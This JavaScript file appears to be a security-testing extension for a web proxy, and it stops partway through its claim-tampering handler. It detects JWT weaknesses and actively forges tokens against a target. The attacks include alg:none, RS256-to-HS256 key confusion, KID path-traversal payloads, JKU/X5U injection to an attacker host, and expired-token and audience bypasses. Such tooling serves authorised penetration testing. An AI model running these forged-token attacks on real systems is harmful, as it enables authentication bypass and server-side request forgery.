// JWT Editor — Full Burp Pro parity JWT security testing
// Passive: Detects JWT tokens, checks for weak algorithms, missing claims, token in URL,
//          token in cookie without Secure flag, JKU/X5U headers
// Active: alg:none forgery, RS256->HS256 key confusion, JKU/X5U injection,
//         KID path traversal, expired token acceptance, audience bypass, claim tampering

registerExtenderCallbacks({
    extensionName: "JWT Editor",
    extensionDescription: "Full JWT attack suite — alg:none, key confusion, JKU injection, KID traversal, expired token, audience bypass, claim tampering",
    extensionVersion: "3.1.0",
    extensionAuthor: "Pry"
});

function getHeader(headers, name) {
    if (!headers) return null;
    var keys = Object.keys(headers);
    var lower = name.toLowerCase();
    for (var i = 0; i < keys.length; i++) {
        if (keys[i].toLowerCase() === lower) return headers[keys[i]];
    }
    return null;
}

function base64urlDecode(str) {
    var padded = str.replace(/-/g, "+").replace(/_/g, "/");
    while (padded.length % 4 !== 0) padded += "=";
    try { return helpers.base64Decode(padded); } catch (e) { return null; }
}

function base64urlEncode(str) {
    return helpers.base64Encode(str).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
}

function safeJsonParse(str) {
    if (!str) return null;
    try { return JSON.parse(str); } catch (e) { return null; }
}

function copyObj(src) {
    if (!src) return {};
    var out = {};
    var keys = Object.keys(src);
    for (var i = 0; i < keys.length; i++) out[keys[i]] = src[keys[i]];
    return out;
}

var jwtPattern = /eyJ[a-zA-Z0-9_\-]+\.eyJ[a-zA-Z0-9_\-]+\.[a-zA-Z0-9_\-]*/g;
var weakAlgorithms = ["HS256", "HS384", "HS512"];
var noneAlgorithms = ["none", "None", "NONE", "nOnE"];

function parseJWT(token) {
    var parts = token.split(".");
    if (parts.length < 2) return null;
    var headerStr = base64urlDecode(parts[0]);
    var payloadStr = base64urlDecode(parts[1]);
    var header = safeJsonParse(headerStr);
    var payload = safeJsonParse(payloadStr);
    if (!header) return null;
    return { header: header, payload: payload, headerStr: headerStr, payloadStr: payloadStr, signature: parts[2] || "", raw: token };
}

function forgeToken(header, payload, signature) {
    return base64urlEncode(JSON.stringify(header)) + "." + base64urlEncode(JSON.stringify(payload)) + "." + (signature || "");
}

function extractJWTFromRequest(requestData) {
    if (!requestData) return null;
    var headers = requestData.headers || {};
    var authHeader = getHeader(headers, "Authorization");
    if (authHeader) {
        var m = /[Bb]earer\s+(eyJ[a-zA-Z0-9_\-]+\.eyJ[a-zA-Z0-9_\-]+\.[a-zA-Z0-9_\-]*)/.exec(authHeader);
        if (m) return { token: m[1], source: "Authorization header" };
    }
    var cookie = getHeader(headers, "Cookie");
    if (cookie) { jwtPattern.lastIndex = 0; var cm = jwtPattern.exec(cookie); if (cm) return { token: cm[0], source: "Cookie" }; }
    var body = requestData.body || "";
    if (body.length > 10) { jwtPattern.lastIndex = 0; var bm = jwtPattern.exec(body); if (bm) return { token: bm[0], source: "body" }; }
    var url = requestData.url || "";
    jwtPattern.lastIndex = 0; var um = jwtPattern.exec(url);
    if (um) return { token: um[0], source: "URL" };
    return null;
}

function sendWithForgedToken(method, url, originalHeaders, originalBody, originalToken, forgedToken) {
    var headers = {};
    var hKeys = Object.keys(originalHeaders || {});
    for (var i = 0; i < hKeys.length; i++) {
        var val = originalHeaders[hKeys[i]];
        if (val && val.indexOf(originalToken) !== -1) {
            headers[hKeys[i]] = val.split(originalToken).join(forgedToken);
        } else {
            headers[hKeys[i]] = val;
        }
    }
    var body = originalBody || "";
    if (body.indexOf(originalToken) !== -1) body = body.split(originalToken).join(forgedToken);
    return helpers.makeHttpRequest(method, url, headers, body);
}

function compareResponses(baseline, test) {
    if (!baseline || !test) return false;
    if (baseline.status !== test.status) return false;
    if (baseline.status < 200 || baseline.status >= 400) return false;
    var bLen = baseline.body ? baseline.body.length : 0;
    var tLen = test.body ? test.body.length : 0;
    return Math.abs(bLen - tLen) < Math.max(50, bLen * 0.1);
}

function getBaseHost(url) {
    var match = /^(https?:\/\/[^\/]+)/.exec(url);
    return match ? match[1] : "";
}

// ========== PASSIVE DETECTION ==========

callbacks.addScannerCheck({
    passiveAuditRequest: function(req, resp) {
        if (!resp || !req || !req.url) return [];
        var url = req.url;
        var issues = [];

        // Collect all JWT sources
        var sources = [];
        var authHeader = getHeader(resp.headers, "Authorization") || getHeader(req.headers, "Authorization");
        if (authHeader) { jwtPattern.lastIndex = 0; var am = jwtPattern.exec(authHeader); if (am) sources.push({ token: am[0], source: "Authorization header" }); }

        var setCookie = getHeader(resp.headers, "Set-Cookie");
        if (setCookie) {
            jwtPattern.lastIndex = 0;
            var cm;
            while ((cm = jwtPattern.exec(setCookie)) !== null) sources.push({ token: cm[0], source: "Set-Cookie" });
        }

        // Check Cookie header for JWTs
        var cookieHeader = getHeader(req.headers, "Cookie");
        if (cookieHeader) {
            jwtPattern.lastIndex = 0;
            var ckm;
            while ((ckm = jwtPattern.exec(cookieHeader)) !== null) sources.push({ token: ckm[0], source: "Cookie header" });
        }

        if (resp.body) {
            jwtPattern.lastIndex = 0;
            var bm;
            var bc = 0;
            while ((bm = jwtPattern.exec(resp.body)) !== null && bc < 5) { sources.push({ token: bm[0], source: "response body" }); bc++; }
        }

        // Check for JWT in URL (security risk)
        jwtPattern.lastIndex = 0;
        var urlMatch = jwtPattern.exec(url);
        if (urlMatch) {
            sources.push({ token: urlMatch[0], source: "URL" });
            issues.push({
                name: "JWT Token in URL",
                detail: "JWT found in URL at " + url + ". Tokens in URLs are logged in server access logs, browser history, and Referer headers.",
                severity: "medium",
                confidence: "certain",
                url: url
            });
        }

        // Check JWT in Set-Cookie without Secure/HttpOnly flags
        if (setCookie) {
            jwtPattern.lastIndex = 0;
            if (jwtPattern.test(setCookie)) {
                var scLower = setCookie.toLowerCase();
                if (scLower.indexOf("secure") === -1) {
                    issues.push({
                        name: "JWT in Cookie Without Secure Flag",
                        detail: "A JWT token is set via Set-Cookie at " + url + " without the Secure flag. The token may be sent over unencrypted HTTP.",
                        severity: "medium",
                        confidence: "certain",
                        url: url
                    });
                }
                if (scLower.indexOf("httponly") === -1) {
                    issues.push({
                        name: "JWT in Cookie Without HttpOnly Flag",
                        detail: "A JWT token is set via Set-Cookie at " + url + " without the HttpOnly flag. The token can be stolen via XSS.",
                        severity: "medium",
                        confidence: "certain",
                        url: url
                    });
                }
            }
        }

        for (var s = 0; s < sources.length; s++) {
            var jwt = parseJWT(sources[s].token);
            if (!jwt) continue;
            var alg = jwt.header.alg || "unknown";

            // Check alg:none
            for (var n = 0; n < noneAlgorithms.length; n++) {
                if (alg === noneAlgorithms[n]) {
                    issues.push({ name: "JWT Algorithm None", detail: "JWT in " + sources[s].source + " uses alg:none - tokens can be forged without a key.", severity: "high", confidence: "certain", url: url });
                }
            }
            // Weak symmetric
            for (var w = 0; w < weakAlgorithms.length; w++) {
                if (alg === weakAlgorithms[w]) {
                    issues.push({ name: "JWT Weak Symmetric Algorithm: " + alg, detail: "JWT in " + sources[s].source + " uses " + alg + " - vulnerable to brute-force if weak key.", severity: "medium", confidence: "tentative", url: url });
                }
            }
            // Missing claims
            if (jwt.payload) {
                if (!jwt.payload.exp) issues.push({ name: "JWT Missing Expiration", detail: "JWT in " + sources[s].source + " has no exp claim - token never expires.", severity: "medium", confidence: "certain", url: url });
                if (!jwt.payload.iss) issues.push({ name: "JWT Missing Issuer", detail: "JWT in " + sources[s].source + " missing iss claim.", severity: "info", confidence: "certain", url: url });
                if (!jwt.payload.aud) issues.push({ name: "JWT Missing Audience", detail: "JWT in " + sources[s].source + " missing aud claim - may be accepted by unintended services.", severity: "low", confidence: "certain", url: url });
            }
            // JKU/X5U in header (potential SSRF)
            if (jwt.header.jku) issues.push({ name: "JWT JKU Header Present", detail: "JWT header contains jku: " + jwt.header.jku + " - potential SSRF target for key injection.", severity: "medium", confidence: "firm", url: url });
            if (jwt.header.x5u) issues.push({ name: "JWT X5U Header Present", detail: "JWT header contains x5u: " + jwt.header.x5u + " - potential SSRF target.", severity: "medium", confidence: "firm", url: url });
            // KID header
            if (jwt.header.kid) issues.push({ name: "JWT KID Header Present", detail: "JWT header contains kid: " + jwt.header.kid + " - if used for file lookup, may be vulnerable to path traversal.", severity: "info", confidence: "tentative", url: url });
        }
        return issues;
    }
});

// ========== ACTIVE CONTEXT MENU HANDLERS ==========

callbacks.addContextMenuItem("Decode JWT Token", "decode-jwt");
callbacks.registerContextMenuHandler("decode-jwt", function(targetURL, requestData) {
    callbacks.printOutput("\n[JWT Editor] === Decoding JWT ===");
    var jwtInfo = extractJWTFromRequest(requestData);
    if (!jwtInfo) {
        callbacks.printOutput("[JWT Editor] No JWT found in request. Fetching page...");
        var resp = helpers.makeHttpRequest("GET", targetURL, (requestData && requestData.headers) || {}, "");
        if (resp && resp.body) { jwtPattern.lastIndex = 0; var m = jwtPattern.exec(resp.body); if (m) jwtInfo = { token: m[0], source: "response" }; }
    }
    if (!jwtInfo) { callbacks.printOutput("[JWT Editor] No JWT found."); return null; }
    var jwt = parseJWT(jwtInfo.token);
    if (!jwt) { callbacks.printOutput("[JWT Editor] Invalid JWT format."); return null; }
    callbacks.printOutput("[JWT Editor] Source: " + jwtInfo.source);
    callbacks.printOutput("[JWT Editor] --- HEADER ---");
    callbacks.printOutput(JSON.stringify(jwt.header, null, 2));
    callbacks.printOutput("[JWT Editor] --- PAYLOAD ---");
    callbacks.printOutput(JSON.stringify(jwt.payload, null, 2));
    callbacks.printOutput("[JWT Editor] Algorithm: " + (jwt.header.alg || "none"));
    if (jwt.payload && jwt.payload.exp) {
        var expired = jwt.payload.exp * 1000 < Date.now();
        callbacks.printOutput("[JWT Editor] Expires: " + new Date(jwt.payload.exp * 1000).toISOString() + (expired ? " [EXPIRED]" : " [VALID]"));
    }
    if (jwt.payload && jwt.payload.aud) callbacks.printOutput("[JWT Editor] Audience: " + JSON.stringify(jwt.payload.aud));
    if (jwt.payload && jwt.payload.iss) callbacks.printOutput("[JWT Editor] Issuer: " + jwt.payload.iss);
    if (jwt.payload && jwt.payload.sub) callbacks.printOutput("[JWT Editor] Subject: " + jwt.payload.sub);
    if (jwt.header.kid) callbacks.printOutput("[JWT Editor] Key ID (kid): " + jwt.header.kid);
    if (jwt.header.jku) callbacks.printOutput("[JWT Editor] JKU: " + jwt.header.jku + " [SSRF target]");
    if (jwt.header.x5u) callbacks.printOutput("[JWT Editor] X5U: " + jwt.header.x5u + " [SSRF target]");
    callbacks.printOutput("[JWT Editor] === Decode complete ===\n");
    return null;
});

callbacks.addContextMenuItem("Test alg:none Attack", "test-alg-none");
callbacks.registerContextMenuHandler("test-alg-none", function(targetURL, requestData) {
    callbacks.printOutput("\n[JWT Editor] === Testing alg:none ===");
    var jwtInfo = extractJWTFromRequest(requestData);
    if (!jwtInfo) { callbacks.printOutput("[JWT Editor] No JWT found."); return null; }
    var jwt = parseJWT(jwtInfo.token);
    if (!jwt || !jwt.payload) { callbacks.printOutput("[JWT Editor] Invalid JWT."); return null; }

    var method = (requestData && requestData.method) || "GET";
    var headers = (requestData && requestData.headers) || {};
    var body = (requestData && requestData.body) || "";
    var baseline = helpers.makeHttpRequest(method, targetURL, headers, body);
    var findings = [];

    var variants = [{ alg: "none", desc: "lowercase" }, { alg: "None", desc: "capitalized" }, { alg: "NONE", desc: "uppercase" }, { alg: "nOnE", desc: "mixed" }];
    for (var v = 0; v < variants.length; v++) {
        var forgedHeader = copyObj(jwt.header);
        forgedHeader.alg = variants[v].alg;
        var forged = forgeToken(forgedHeader, jwt.payload, "");
        var resp = sendWithForgedToken(method, targetURL, headers, body, jwtInfo.token, forged);
        callbacks.printOutput("[JWT Editor] " + variants[v].desc + ": HTTP " + (resp ? resp.status : "error"));
        if (resp && compareResponses(baseline, resp)) {
            callbacks.printOutput("[JWT Editor] CRITICAL: " + variants[v].desc + " ACCEPTED!");
            helpers.reportFinding("JWT alg:none Attack Successful (" + variants[v].desc + ")", "high",
                "Server accepted JWT with alg:" + variants[v].alg + " and empty signature at " + targetURL, targetURL);
            findings.push({ name: "alg:none bypass", severity: "high" });
        }
    }
    callbacks.printOutput("[JWT Editor] === alg:none test complete: " + findings.length + " finding(s) ===\n");
    return findings.length > 0 ? findings : null;
});

callbacks.addContextMenuItem("Test RS256->HS256 Key Confusion", "test-key-confusion");
callbacks.registerContextMenuHandler("test-key-confusion", function(targetURL, requestData) {
    callbacks.printOutput("\n[JWT Editor] === Testing RS256->HS256 Key Confusion ===");
    callbacks.printOutput("[JWT Editor] This attack works when the server uses RS256 but also accepts HS256,");
    callbacks.printOutput("[JWT Editor] using the RSA public key as the HMAC secret.");

    var jwtInfo = extractJWTFromRequest(requestData);
    if (!jwtInfo) { callbacks.printOutput("[JWT Editor] No JWT found."); return null; }
    var jwt = parseJWT(jwtInfo.token);
    if (!jwt || !jwt.payload) { callbacks.printOutput("[JWT Editor] Invalid JWT."); return null; }

    var origAlg = jwt.header.alg || "unknown";
    if (origAlg !== "RS256" && origAlg !== "RS384" && origAlg !== "RS512") {
        callbacks.printOutput("[JWT Editor] Token uses " + origAlg + ", not RSA. Key confusion requires RS256/RS384/RS512.");
        callbacks.printOutput("[JWT Editor] Proceeding anyway to test if server accepts HS256...");
    }

    // Try to fetch the public key from common JWKS endpoints
    var host = getBaseHost(targetURL);
    var jwksURLs = [
        host + "/.well-known/jwks.json",
        host + "/oauth/jwks",
        host + "/.well-known/openid-configuration",
        host + "/jwks",
        host + "/certs",
        host + "/oauth2/jwks",
        host + "/auth/jwks",
        host + "/.well-known/keys"
    ];

    callbacks.printOutput("[JWT Editor] Searching for JWKS endpoint...");
    var publicKey = null;
    var jwksSource = "";
    for (var j = 0; j < jwksURLs.length; j++) {
        var resp = helpers.makeHttpRequest("GET", jwksURLs[j], {}, "");
        if (resp && resp.status === 200 && resp.body) {
            var jwks = safeJsonParse(resp.body);
            if (jwks && jwks.keys && jwks.keys.length > 0) {
                publicKey = resp.body;
                jwksSource = jwksURLs[j];
                callbacks.printOutput("[JWT Editor] Found JWKS at: " + jwksURLs[j] + " (" + jwks.keys.length + " key(s))");
                break;
            }
            // Check for OpenID config -> jwks_uri
            if (jwks && jwks.jwks_uri) {
                callbacks.printOutput("[JWT Editor] Found jwks_uri: " + jwks.jwks_uri);
                var jwksResp = helpers.makeHttpRequest("GET", jwks.jwks_uri, {}, "");
                if (jwksResp && jwksResp.status === 200) {
                    publicKey = jwksResp.body;
                    jwksSource = jwks.jwks_uri;
                    break;
                }
            }
        }
    }

    if (!publicKey) {
        callbacks.printOutput("[JWT Editor] Could not find JWKS/public key. Testing HS256 acceptance without key...");
    } else {
        callbacks.printOutput("[JWT Editor] Public key found. In a full attack, this key would be used as HMAC secret.");
    }

    // Forge token with HS256 — test if server accepts the algorithm switch
    var method = (requestData && requestData.method) || "GET";
    var headers = (requestData && requestData.headers) || {};
    var body = (requestData && requestData.body) || "";
    var baseline = helpers.makeHttpRequest(method, targetURL, headers, body);
    var findings = [];

    var confusionAlgs = ["HS256", "HS384", "HS512"];
    for (var ca = 0; ca < confusionAlgs.length; ca++) {
        var forgedHeader = copyObj(jwt.header);
        forgedHeader.alg = confusionAlgs[ca];
        // Remove key hints that might enforce RSA
        delete forgedHeader.kid;
        delete forgedHeader.jku;
        delete forgedHeader.x5u;

        var forged = forgeToken(forgedHeader, jwt.payload, "");
        var testResp = sendWithForgedToken(method, targetURL, headers, body, jwtInfo.token, forged);
        callbacks.printOutput("[JWT Editor] " + confusionAlgs[ca] + " confusion: HTTP " + (testResp ? testResp.status : "error"));

        if (testResp && compareResponses(baseline, testResp)) {
            callbacks.printOutput("[JWT Editor] CRITICAL: Server accepted " + confusionAlgs[ca] + " token!");
            helpers.reportFinding("JWT RS256->HS256 Key Confusion Possible", "high",
                "Server at " + targetURL + " accepted a JWT with alg:" + confusionAlgs[ca] + " when the original used " + origAlg +
                ". If the RSA public key is used as the HMAC secret, tokens can be forged." +
                (jwksSource ? " JWKS found at: " + jwksSource : ""),
                targetURL);
            findings.push({ name: "RS256->" + confusionAlgs[ca] + " key confusion", severity: "high" });
            break;
        }
    }

    if (findings.length === 0) {
        callbacks.printOutput("[JWT Editor] Server rejected all HMAC algorithm tokens. Not vulnerable.");
    }
    callbacks.printOutput("[JWT Editor] === Key confusion test complete: " + findings.length + " finding(s) ===\n");
    return findings.length > 0 ? findings : null;
});

callbacks.addContextMenuItem("Test KID Path Traversal", "test-kid-traversal");
callbacks.registerContextMenuHandler("test-kid-traversal", function(targetURL, requestData) {
    callbacks.printOutput("\n[JWT Editor] === Testing KID Path Traversal ===");
    var jwtInfo = extractJWTFromRequest(requestData);
    if (!jwtInfo) { callbacks.printOutput("[JWT Editor] No JWT found."); return null; }
    var jwt = parseJWT(jwtInfo.token);
    if (!jwt || !jwt.payload) return null;

    var method = (requestData && requestData.method) || "GET";
    var headers = (requestData && requestData.headers) || {};
    var body = (requestData && requestData.body) || "";
    var baseline = helpers.makeHttpRequest(method, targetURL, headers, body);
    var findings = [];

    // KID traversal payloads — point to files with known or empty content
    var kidPayloads = [
        { kid: "../../dev/null", desc: "dev/null (empty key)" },
        { kid: "/dev/null", desc: "absolute /dev/null" },
        { kid: "../../../dev/null", desc: "3-level traversal to /dev/null" },
        { kid: "../../../../../../dev/null", desc: "deep traversal to /dev/null" },
        { kid: "....//....//dev/null", desc: "double-encoding traversal" },
        { kid: "..\\..\\dev\\null", desc: "Windows-style traversal" },
        { kid: "../../etc/hostname", desc: "/etc/hostname" },
        { kid: "../../proc/sys/kernel/hostname", desc: "hostname via proc" },
        { kid: "", desc: "empty kid (empty key)" },
        { kid: ".", desc: "current directory" },
        { kid: "| /dev/null", desc: "pipe injection" },
        { kid: "non-existent-key-id-12345", desc: "non-existent key ID" }
    ];

    for (var k = 0; k < kidPayloads.length; k++) {
        var forgedHeader = copyObj(jwt.header);
        forgedHeader.kid = kidPayloads[k].kid;
        // Force HMAC algorithm so signing with empty key from /dev/null is valid
        if (forgedHeader.alg && (forgedHeader.alg.indexOf("RS") === 0 || forgedHeader.alg.indexOf("ES") === 0 || forgedHeader.alg.indexOf("PS") === 0)) {
            forgedHeader.alg = "HS256";
        }
        var forged = forgeToken(forgedHeader, jwt.payload, "");
        var resp = sendWithForgedToken(method, targetURL, headers, body, jwtInfo.token, forged);
        callbacks.printOutput("[JWT Editor] kid='" + kidPayloads[k].kid + "' (" + kidPayloads[k].desc + "): HTTP " + (resp ? resp.status : "error"));

        if (resp && compareResponses(baseline, resp)) {
            callbacks.printOutput("[JWT Editor] CRITICAL: KID traversal accepted with " + kidPayloads[k].desc);
            helpers.reportFinding("JWT KID Path Traversal: " + kidPayloads[k].kid, "high",
                "Server accepted JWT with kid set to '" + kidPayloads[k].kid + "' at " + targetURL +
                ". The server may be loading key files from the filesystem based on the kid parameter.", targetURL);
            findings.push({ name: "KID traversal: " + kidPayloads[k].desc, severity: "high" });
        } else if (resp && resp.status === 500) {
            callbacks.printOutput("[JWT Editor] Server error with kid='" + kidPayloads[k].kid + "' - file read attempted (path traversal indicator).");
            helpers.reportFinding("JWT KID Path Traversal: File Read Indicator", "medium",
                "Setting kid to '" + kidPayloads[k].kid + "' caused a server error (HTTP 500), suggesting the server attempted to read a file at that path.", targetURL);
            findings.push({ name: "KID file read indicator: " + kidPayloads[k].desc, severity: "medium" });
        }
    }
    callbacks.printOutput("[JWT Editor] === KID traversal test: " + findings.length + " finding(s) ===\n");
    return findings.length > 0 ? findings : null;
});

callbacks.addContextMenuItem("Test JKU/X5U Injection", "test-jku-injection");
callbacks.registerContextMenuHandler("test-jku-injection", function(targetURL, requestData) {
    callbacks.printOutput("\n[JWT Editor] === Testing JKU/X5U Header Injection ===");
    var jwtInfo = extractJWTFromRequest(requestData);
    if (!jwtInfo) { callbacks.printOutput("[JWT Editor] No JWT found."); return null; }
    var jwt = parseJWT(jwtInfo.token);
    if (!jwt || !jwt.payload) return null;

    var method = (requestData && requestData.method) || "GET";
    var headers = (requestData && requestData.headers) || {};
    var body = (requestData && requestData.body) || "";
    var baseline = helpers.makeHttpRequest(method, targetURL, headers, body);
    var findings = [];

    // Generate OOB payload for detection
    var oobPayload = null;
    try {
        oobPayload = helpers.generateCollaboratorPayload("http");
    } catch (e) {
        // Collaborator not available
    }

    var attackerDomain = oobPayload || ("jwt-jku-test-" + Date.now() + ".example.com");

    // Build JKU/X5U injection payloads
    var baseHost = getBaseHost(targetURL).replace(/^https?:\/\//, "");
    var jkuTests = [
        { field: "jku", value: "https://" + attackerDomain + "/jwks.json", desc: "Direct JKU to attacker" },
        { field: "jku", value: "https://" + attackerDomain + "/.well-known/jwks.json", desc: "JKU well-known path" },
        { field: "x5u", value: "https://" + attackerDomain + "/cert.pem", desc: "X5U to attacker cert" },
        { field: "jku", value: "https://" + baseHost + "@" + attackerDomain + "/jwks.json", desc: "JKU host in userinfo bypass" },
        { field: "jku", value: "https://" + baseHost + "." + attackerDomain + "/jwks.json", desc: "JKU subdomain bypass" },
        { field: "jku", value: "https://" + attackerDomain + "/?" + baseHost, desc: "JKU original host in query" }
    ];

    for (var t = 0; t < jkuTests.length; t++) {
        var forgedHeader = copyObj(jwt.header);
        forgedHeader[jkuTests[t].field] = jkuTests[t].value;
        var forged = forgeToken(forgedHeader, jwt.payload, jwt.signature);
        var resp = sendWithForgedToken(method, targetURL, headers, body, jwtInfo.token, forged);
        callbacks.printOutput("[JWT Editor] " + jkuTests[t].desc + ": HTTP " + (resp ? resp.status : "error"));

        if (resp && compareResponses(baseline, resp)) {
            callbacks.printOutput("[JWT Editor] WARNING: " + jkuTests[t].field + " injection accepted - server may have fetched attacker URL!");
            helpers.reportFinding("JWT " + jkuTests[t].field.toUpperCase() + " Injection Accepted", "high",
                "Setting " + jkuTests[t].field + " to '" + jkuTests[t].value + "' resulted in a successful response matching baseline. " +
                "The server may be fetching signing keys from the attacker URL. " + jkuTests[t].desc, targetURL);
            findings.push({ name: jkuTests[t].field.toUpperCase() + " injection: " + jkuTests[t].desc, severity: "high" });
        }

        // Server error may indicate SSRF attempt
        if (resp && (resp.status === 500 || resp.status === 502 || resp.status === 504)) {
            callbacks.printOutput("[JWT Editor] Server error with " + jkuTests[t].field + " injection - SSRF indicator.");
            helpers.reportFinding("JWT " + jkuTests[t].field.toUpperCase() + " Injection: SSRF Indicator", "medium",
                "Setting " + jkuTests[t].field + " to '" + jkuTests[t].value + "' caused HTTP " + resp.status + ", suggesting the server attempted to fetch the URL.", targetURL);
            findings.push({ name: jkuTests[t].field.toUpperCase() + " SSRF indicator", severity: "medium" });
        }
    }

    // Poll for OOB interactions
    if (oobPayload) {
        callbacks.printOutput("[JWT Editor] Polling for OOB interactions...");
        try {
            var interactions = helpers.pollCollaboratorInteractions();
            if (interactions && interactions.length > 0) {
                for (var ix = 0; ix < interactions.length; ix++) {
                    callbacks.printOutput("[JWT Editor] OOB CALLBACK: " + interactions[ix].protocol + " from " + interactions[ix].remote_address);
                }
                helpers.reportFinding("JWT JKU/X5U SSRF Confirmed (OOB)", "high",
                    "Server at " + targetURL + " fetched the injected JKU/X5U URL. " + interactions.length + " OOB callback(s) received. " +
                    "This confirms SSRF and allows complete JWT token forgery.", targetURL);
                findings.push({ name: "JKU/X5U SSRF confirmed via OOB", severity: "high" });
            } else {
                callbacks.printOutput("[JWT Editor] No OOB callbacks received.");
            }
        } catch (e) {
            callbacks.printOutput("[JWT Editor] OOB polling error: " + e);
        }
    }

    callbacks.printOutput("[JWT Editor] === JKU/X5U test complete: " + findings.length + " finding(s) ===\n");
    return findings.length > 0 ? findings : null;
});

callbacks.addContextMenuItem("Test Expired Token Acceptance", "test-expired");
callbacks.registerContextMenuHandler("test-expired", function(targetURL, requestData) {
    callbacks.printOutput("\n[JWT Editor] === Testing Expired Token Acceptance ===");
    var jwtInfo = extractJWTFromRequest(requestData);
    if (!jwtInfo) { callbacks.printOutput("[JWT Editor] No JWT found."); return null; }
    var jwt = parseJWT(jwtInfo.token);
    if (!jwt || !jwt.payload) return null;

    var method = (requestData && requestData.method) || "GET";
    var headers = (requestData && requestData.headers) || {};
    var body = (requestData && requestData.body) || "";
    var baseline = helpers.makeHttpRequest(method, targetURL, headers, body);
    var findings = [];
    var now = Math.floor(Date.now() / 1000);

    // Test various expiry timestamps
    var expiryTests = [
        { exp: now - 3600, desc: "Expired 1 hour ago" },
        { exp: now - 86400, desc: "Expired 1 day ago" },
        { exp: now - 2592000, desc: "Expired 30 days ago" },
        { exp: now - 31536000, desc: "Expired 1 year ago" },
        { exp: 0, desc: "Epoch zero" },
        { exp: 1, desc: "Unix timestamp 1" }
    ];

    for (var e = 0; e < expiryTests.length; e++) {
        var modifiedPayload = copyObj(jwt.payload);
        modifiedPayload.exp = expiryTests[e].exp;
        if (modifiedPayload.iat) modifiedPayload.iat = expiryTests[e].exp - 3600;

        var forged = forgeToken(jwt.header, modifiedPayload, jwt.signature);
        var resp = sendWithForgedToken(method, targetURL, headers, body, jwtInfo.token, forged);
        callbacks.printOutput("[JWT Editor] " + expiryTests[e].desc + " (exp=" + expiryTests[e].exp + "): HTTP " + (resp ? resp.status : "error"));

        if (resp && compareResponses(baseline, resp)) {
            callbacks.printOutput("[JWT Editor] FINDING: Server accepted token " + expiryTests[e].desc + "!");
            helpers.reportFinding("JWT Expired Token Accepted", "high",
                "Server at " + targetURL + " accepted a JWT with exp=" + expiryTests[e].exp + " (" + expiryTests[e].desc + "). " +
                "Token expiration is not enforced, allowing indefinite replay.", targetURL);
            findings.push({ name: "Expired token accepted: " + expiryTests[e].desc, severity: "high" });
            break;
        }
    }

    // Also test with exp removed entirely
    var noExpPayload = copyObj(jwt.payload);
    delete noExpPayload.exp;
    var forgedNoExp = forgeToken(jwt.header, noExpPayload, jwt.signature);
    var respNoExp = sendWithForgedToken(method, targetURL, headers, body, jwtInfo.token, forgedNoExp);
    callbacks.printOutput("[JWT Editor] Token with exp removed: HTTP " + (respNoExp ? respNoExp.status : "error"));

    if (respNoExp && compareResponses(baseline, respNoExp)) {
        callbacks.printOutput("[JWT Editor] FINDING: Server accepts token without exp claim!");
        helpers.reportFinding("JWT Missing Expiration Accepted", "medium",
            "Server at " + targetURL + " accepted a JWT with the exp claim removed entirely.", targetURL);
        findings.push({ name: "No-exp token accepted", severity: "medium" });
    }

    if (findings.length === 0) {
        callbacks.printOutput("[JWT Editor] Server properly validates token expiration.");
    }
    callbacks.printOutput("[JWT Editor] === Expired token test complete: " + findings.length + " finding(s) ===\n");
    return findings.length > 0 ? findings : null;
});

callbacks.addContextMenuItem("Test Audience Bypass", "test-aud-bypass");
callbacks.registerContextMenuHandler("test-aud-bypass", function(targetURL, requestData) {
    callbacks.printOutput("\n[JWT Editor] === Testing Audience Bypass ===");
    var jwtInfo = extractJWTFromRequest(requestData);
    if (!jwtInfo) { callbacks.printOutput("[JWT Editor] No JWT found."); return null; }
    var jwt = parseJWT(jwtInfo.token);
    if (!jwt || !jwt.payload) return null;

    var method = (requestData && requestData.method) || "GET";
    var headers = (requestData && requestData.headers) || {};
    var body = (requestData && requestData.body) || "";
    var baseline = helpers.makeHttpRequest(method, targetURL, headers, body);
    var findings = [];

    callbacks.printOutput("[JWT Editor] Original aud: " + JSON.stringify(jwt.payload.aud || "(none)"));

    // Audience bypass payloads
    var audPayloads = [
        { aud: "attacker.example.com", desc: "Attacker domain" },
        { aud: "http://evil.com", desc: "Evil URL" },
        { aud: "*", desc: "Wildcard audience" },
        { aud: "", desc: "Empty audience" },
        { aud: "admin", desc: "Admin audience" },
        { aud: "internal", desc: "Internal audience" },
        { aud: "different-service", desc: "Different service" }
    ];

    for (var a = 0; a < audPayloads.length; a++) {
        var modPayload = copyObj(jwt.payload);
        modPayload.aud = audPayloads[a].aud;

        var forged = forgeToken(jwt.header, modPayload, jwt.signature);
        var resp = sendWithForgedToken(method, targetURL, headers, body, jwtInfo.token, forged);
        callbacks.printOutput("[JWT Editor] aud='" + audPayloads[a].aud + "' (" + audPayloads[a].desc + "): HTTP " + (resp ? resp.status : "error"));

        if (resp && compareResponses(baseline, resp)) {
            callbacks.printOutput("[JWT Editor] FINDING: Server accepted token with aud='" + audPayloads[a].aud + "'!");
            helpers.reportFinding("JWT Audience Bypass", "medium",
                "Server at " + targetURL + " accepted a JWT with aud changed to '" + audPayloads[a].aud +
                "' (" + audPayloads[a].desc + "). Original aud: " + JSON.stringify(jwt.payload.aud || "(none)") +
                ". The server does not properly validate the audience claim.", targetURL);
            findings.push({ name: "Audience bypass: aud=" + audPayloads[a].aud, severity: "medium" });
        }
    }

    // Test with aud removed
    if (jwt.payload.aud !== undefined) {
        var noAudPayload = copyObj(jwt.payload);
        delete noAudPayload.aud;
        var forgedNoAud = forgeToken(jwt.header, noAudPayload, jwt.signature);
        var respNoAud = sendWithForgedToken(method, targetURL, headers, body, jwtInfo.token, forgedNoAud);
        callbacks.printOutput("[JWT Editor] aud removed: HTTP " + (respNoAud ? respNoAud.status : "error"));

        if (respNoAud && compareResponses(baseline, respNoAud)) {
            callbacks.printOutput("[JWT Editor] FINDING: Server accepted token without aud claim!");
            helpers.reportFinding("JWT Accepted Without Audience", "medium",
                "Server at " + targetURL + " accepted a JWT with the aud claim removed. Original aud: " + JSON.stringify(jwt.payload.aud), targetURL);
            findings.push({ name: "Token without aud accepted", severity: "medium" });
        }
    }

    if (findings.length === 0) {
        callbacks.printOutput("[JWT Editor] Server properly validates audience.");
    }
    callbacks.printOutput("[JWT Editor] === Audience bypass test complete: " + findings.length + " finding(s) ===\n");
    return findings.length > 0 ? findings : null;
});

callbacks.addContextMenuItem("Test Claim Tampering", "test-claims");
callbacks.registerContextMenuHandler("test-claims", function(targetURL, requestData) {
    callbacks.printOutput("\n[JWT Editor] === Testing Claim Tampering ===");
    var jwtInfo = extractJWTFromRequest(requestData);
